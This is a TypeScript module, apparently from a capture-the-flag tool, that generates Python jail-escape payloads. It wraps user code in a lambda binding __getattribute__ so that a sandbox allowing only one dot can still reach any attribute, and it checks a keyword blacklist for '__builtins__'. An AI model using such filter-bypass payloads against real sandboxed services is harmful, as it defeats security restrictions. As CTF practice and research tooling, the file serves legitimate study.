import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';
import { codeUsesBuiltins } from '../../utils/pythonBuiltins';

/**
 * Single-dot escape technique (jailCTF 2025 "one"):
 * When a jail allows exactly one dot, use:
 *   [G:=(lambda x,*y: x.__getattribute__(*y)), G(obj, 'attr')]
 *
 * This reduces N+1 dots to 1 dot by pre-binding a lambda that accesses
 * __getattribute__ once, then reuses it for all subsequent attribute access.
 *
 * Returns the user's code annotated as a single-dot-aware payload.
 */
export const singleDotEscapeGenerator: PayloadGenerator = {
  name: 'singleDotEscape',
  description:
    'Single-dot lambda wrapper for jails that limit dot access: '
    + '[G:=(lambda x,*y: x.__getattribute__(*y)), ...] — uses exactly one dot '
    + 'to bind __getattribute__ and reuses it for all further attribute access.',
  category: 'advanced',
  generate: (code: string, limitations: LimitationState, _options?: GeneratorOptions): PayloadResult | null => {
    if (!code) return null;

    // Skip if builtins are blocked and user code requires them
    if (limitations.keywordBlacklist?.includes('__builtins__') && codeUsesBuiltins(code)) {
      return null;
    }

    // Wrap user code in a template that demonstrates the single-dot pattern:
    // the lambda G captures __getattribute__; every dot call becomes G(obj, 'attr')
    return {
      payload: `[G:=(lambda x,*y: x.__getattribute__(*y)), ${code}]`,
      technique: 'Single-Dot Lambda Wrapper',
      category: 'advanced',
    };
  },
};
